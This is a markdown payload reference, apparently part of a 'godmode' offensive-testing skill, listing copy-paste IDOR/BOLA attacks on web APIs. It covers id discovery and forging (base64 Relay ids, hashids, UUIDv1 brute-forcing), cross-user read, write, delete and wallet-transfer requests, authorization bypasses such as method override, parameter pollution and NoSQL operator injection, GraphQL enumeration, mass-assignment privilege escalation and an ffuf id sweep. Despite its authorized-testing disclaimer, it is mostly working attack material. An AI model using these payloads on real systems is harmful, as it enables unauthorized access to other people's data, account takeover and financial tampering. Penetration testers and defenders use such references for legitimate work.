# IDOR / BOLA Payload Arsenal — `godmode-idor`

Exhaustive, copy-paste set for finding and confirming object-level authorization gaps. Authorized testing only — use provisioned accounts (A, B, admin), pull the minimum to prove the finding, never bulk-harvest real third-party PII. `SKILL.md` carries the curated subset + methodology; this file is the long tail. Legend: `{ID}` numeric, `{KEY}` opaque, `{B64}` base64 global id, `{SLUG}` tenant.

---

## 1. Reference discovery — every place an object id hides

```text
Path:      /api/users/{ID}/profile   /orders/{ID}   /files/{KEY}/download   /t/{SLUG}/report/{ID}
Query:     ?user_id={ID}  ?account={ID}  ?doc={KEY}  ?tenant={SLUG}  ?next={ID}  ?ref={ID}
Body form: userId={ID}&orderId={ID}
Body JSON: {"userId":{ID}}  {"order":{"id":{ID}}}  {"items":[{"productId":{ID},"ownerId":{ID}}]}
Headers:   X-User-Id  X-Account-Id  X-Tenant-Id  X-Customer-Id  X-Org  X-Impersonate
Cookie:    uid={ID}; tenant={SLUG}; acct={ID}
GraphQL:   node(id:"{B64}")  user(id:{ID})  order(id:"{ID}")  xByIdConnection(id:"{ID}")
Multipart: form-data name="document_id"
Indirect:  S3/GCS object keys, export/report job ids, invite + password-reset tokens,
           websocket message bodies, webhook payload ids, signed-URL path components,
           Location: / Referer: leaks, numeric ids embedded in JWT claims, filenames
Deep/nested ids are the richest: top-level id is checked, the nested one is not.
```

## 2. ID-format analysis & decoders

```bash
# base64 / base64url (very common "opaque" id)
echo 'MTAwMg==' | base64 -d                      # -> 1002
echo 'T3JkZXI6MTAwMg==' | base64 -d               # GraphQL Relay global id -> "Order:1002"
echo -n 'Order:1003' | base64                     # forge the neighbour -> T3JkZXI6MTAwMw==
# hex
python3 -c "print(int('3ea',16))"                 # 0x3ea -> 1002
# hashids (reversible, keyed on a salt; default-salt installs are decodable)
python3 -c "import hashids;print(hashids.Hashids().decode('gY'))"
# Mongo ObjectId: 24 hex = 4-byte ts | 5-byte random | 3-byte counter -> predictable window
python3 -c "import time;print(hex(int(time.time()))[2:])"   # craft the timestamp prefix
# UUID classification
#   v1: time-low/mid/hi + node + clock_seq -> sandwich: your value, victim's, your value again;
#       brute the 100-ns timestamps between them with the known node/clock_seq (AppSec Labs 2024-12-18)
#   v7: 48-bit unix-ms prefix leaks creation time; 74 random bits -> leak, don't brute (RFC 9562)
#   v4: random -> DO NOT brute; LEAK it from list/export/search/graphql/webhook/error
# Snowflake / ULID: time-ordered -> adjacent ids are near in value, enumerable by time
```

Decision: reversible encoding → decode & increment. Time-based (ObjectId/UUIDv1/Snowflake/ULID) → interpolate a narrow window. Pure-random (UUIDv4/CSPRNG) → do not brute; find a feature that *returns* a valid id.

## 3. Horizontal swap (A's session, B's id)

```http
GET /api/v2/users/{B_ID}/messages      Cookie: session=<A>
GET /api/orders/{B_ID}                  Authorization: Bearer <A>
GET /api/t/{B_SLUG}/dashboard           Cookie: session=<A>      # cross-tenant
```

Prove with ONE non-sensitive, clearly-B field (B's own order date / username). Stop.

## 4. Vertical / privileged object

```http
GET  /api/admin/users/{ID}              Cookie: session=<low>
POST /api/users/{ID}/role {"role":"admin"}
GET  /api/internal/accounts/{ID}        # internal route reachable externally
```

## 5. Write / delete / transfer (critical — reversible, authorized objects only)

```http
PUT    /api/orders/{B_ID}      {"shippingAddress":"<test>"}      # tamper another user's order
PATCH  /api/users/{B_ID}       {"email":"<your-controlled>"}     # blind write (account takeover vector)
DELETE /api/files/{B_KEY}                                        # prove on a TEST object only -> show 200
POST   /api/wallet/transfer    {"from":{B_ID},"to":{A_ID},"amt":0.01}   # smallest reversible value
POST   /api/documents/{B_ID}/share {"to":"<you>"}               # grant yourself access (quiet, reversible)
```

Blind IDOR: no body returned but the mutation lands — verify via a side channel (login as B on a test account, email received, 200 vs 403 differential).

## 6. Method / shape / wrapping bypasses

```text
# method swap (one verb guarded, another not)
GET {blocked} -> POST / PUT / PATCH / HEAD / OPTIONS on the same object
# method-override headers honored by some gateways
X-HTTP-Method-Override: GET    X-Method-Override: GET    X-HTTP-Method: GET
# id relocation (authz reads one source, lookup another)
path {blocked} -> ?id={ID} -> {"id":{ID}} body -> X-User-Id header -> cookie
# parameter pollution (server picks a different copy than the authz check)
?id={A_ID}&id={B_ID}     ?id={B_ID}&id={A_ID}     {"id":{A_ID},"id":{B_ID}}
/orders/{A_ID}?id={B_ID}     /orders/{A_ID};id={B_ID}
# type / wrapping juggling
{"id":[{B_ID}]}   {"id":"{B_ID}"}   {"id":{B_ID}.0}   {"id":{"$ne":{A_ID}}}   {"id":{"id":{B_ID}}}
# path confusion / normalization
/api/orders/{B_ID}/     /api/orders/{B_ID}.json     /api/orders/{B_ID}%2f
/api/orders/{A_ID}/../{B_ID}     /api/orders/%2e/{B_ID}
# API version / surface downgrade
/v2/ -> /v1/ -> /beta/ -> /internal/ -> mobile host -> GraphQL equivalent of a locked REST route
# content-type flip
application/json <-> application/x-www-form-urlencoded <-> application/xml
```

## 7. GraphQL BOLA

```graphql
# direct
query { user(id:{B_ID}) { email phone } }
# Relay global node() — frequently skips the per-field/object authz top-level fields have
query { node(id:"{B64}") { ... on Order { total shippingAddress customer { email } } } }
# aliased enumeration in one request (cap to a safe N; this is loud)
query { a:order(id:1001){total} b:order(id:1002){total} c:order(id:1003){total} }
# over-fetch via relation the auth check didn't walk
query { me { organization { members { id email role } } } }
# batched operations (array) to multiply reads past per-request limits
[ {"query":"{order(id:1001){total}}"}, {"query":"{order(id:1002){total}}"} ]
# mutation BOLA (write to another user's object)
mutation { updateOrder(id:{B_ID}, input:{shippingAddress:"<test>"}) { id } }
```

Use InQL to pull the schema and list every id-taking query/mutation; test each with B's token.

## 8. Mass-assignment overlap (target + field in one shot)

```http
PUT /api/users/{B_ID} {"id":{B_ID},"isAdmin":true}          # wrong object + privileged field
PATCH /api/orders/{B_ID} {"status":"paid","amountDue":0}    # tamper another user's state
POST /api/users {"email":"x","role":"admin","emailVerified":true,"balance":9999}
```

Probe unexpected fields: `role isAdmin is_staff verified emailVerified balance credit tenantId ownerId approved`.

## 9. Automation

```text
# Burp Autorize: low-priv (B) Cookie/Authorization as the test identity; browse as A;
#   review every "Bypassed!" and confirm manually (filtered responses fool the classifier).
# Auth Analyzer: two session profiles, auto-replays with each and diffs — good for multi-step flows.
# AuthMatrix: roles (cols) x requests (rows) -> full allow/deny grid for >2 roles.
# ffuf id sweep (SMALL, throttled, authorized): confirm enumerability, don't harvest
ffuf -u https://target.example/api/orders/FUZZ -w <(seq 1000 1010) \
     -H "Cookie: session=<A>" -mc 200 -rate 5
# InQL: GraphQL schema -> generated queries/mutations to triage for missing object authz.
```

## 10. Triage decision table

| Response to a swapped id | Meaning | Next |
|---|---|---|
| 200 + other principal's data | horizontal IDOR confirmed | prove one field, then test write verbs |
| 200 + empty / filtered | scoped read OR post-fetch filter | probe mutation + other fields + error diffs |
| 403 | authz present | run the Bypass Playbook (method/shape/version/path) |
| 404 | often "authorized-denied" in disguise | vary method/shape/version before concluding safe |
| 302 → login | session dropped | re-auth as A, confirm cookie, retry |
| 500 | parser reached — type/shape confused something | pivot to type-juggle / injection (godmode-sqli) |
